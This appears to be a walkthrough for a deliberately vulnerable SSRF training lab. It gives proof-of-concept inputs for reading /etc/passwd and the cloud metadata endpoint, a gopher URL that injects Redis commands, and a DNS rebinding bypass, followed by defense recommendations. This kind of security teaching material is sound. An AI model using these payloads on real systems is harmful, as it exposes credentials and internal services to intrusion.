# SSRF Vulnerable Lab - POC Demonstrations

## Setup

Start the lab with Redis service:

```bash
docker-compose up -d
```

Access: http://localhost:8080

## POC #1: Basic SSRF (No Filters)

**Objective:** Demonstrate unrestricted SSRF reading local files and internal endpoints.

**Steps:**
1. Navigate to "Basic SSRF (no filters)"
2. Try `file:///etc/passwd` → observe file read
3. Try `http://redis:6379/` → observe internal service connection
4. Try `http://169.254.169.254/latest/meta-data/` (if on AWS)

**Key Learning:** No scheme/host validation = full system access

---

## POC #2: Protocol Abuse (Gopher → Redis)

**Objective:** Inject Redis commands via gopher:// to manipulate internal key-value store.

**Attack Chain:**

### Step 1: Test Connectivity
```
URL: gopher://redis:6379/_PING%0D%0A
Expected: +PONG response
```

### Step 2: Write Flag
1. Use the builder: Command=SET, Key=flag, Value=SSRF_SUCCESS
2. Copy generated URL: `gopher://redis:6379/_%2A3%0D%0A%243%0D%0ASET%0D%0A%244%0D%0Aflag%0D%0A%2412%0D%0ASSRF_SUCCESS%0D%0A`
3. Submit → observe `+OK` response

### Step 3: Read Flag
1. Builder: Command=GET, Key=flag
2. Submit generated URL
3. Observe response: `$12\r\nSSRF_SUCCESS\r\n`

**Key Learning:** 
- Gopher bypasses HTTP-only filters
- Can inject raw protocol commands (Redis, memcached, SMTP, FastCGI)
- No authentication required on internal services

---

## POC #3: DNS Rebinding

**Objective:** Bypass IP blacklist using time-of-check/time-of-use race.

**Setup Required:**
- DNS server that alternates between public IP (first lookup) and 127.0.0.1 (second lookup)
- Use services like `rebind.it` or `1u.ms`

**Steps:**
1. Navigate to "DNS Rebinding SSRF"
2. Enter: `http://7f000001.1u.ms/` (resolves to 127.0.0.1)
3. First check: passes (resolves to non-private IP)
4. Second fetch: resolves to 127.0.0.1 → accesses localhost

**Key Learning:** DNS resolution timing attacks defeat IP validation

---

## Defense Recommendations

### For Basic SSRF:
- Allowlist permitted schemes (http/https only)
- Validate and sanitize all URLs
- Use dedicated SSRF proxy with egress filtering

### For Protocol Abuse:
- Block gopher://, file://, ftp://, dict:// schemes
- Use libcurl with `CURLPROTO_HTTP | CURLPROTO_HTTPS` only
- Network segmentation: isolate internal services

### For DNS Rebinding:
- Implement DNS pinning (cache first resolution)
- Re-validate resolved IP before each request
- Use both hostname AND IP blacklists
- Add metadata service firewall rules (169.254.169.254)

---

## Testing Commands

Check Redis from host (optional):
```bash
docker-compose exec redis redis-cli
> GET flag
```

View web logs:
```bash
docker-compose logs -f web
```

Restart services:
```bash
docker-compose restart
```

Stop lab:
```bash
docker-compose down
```
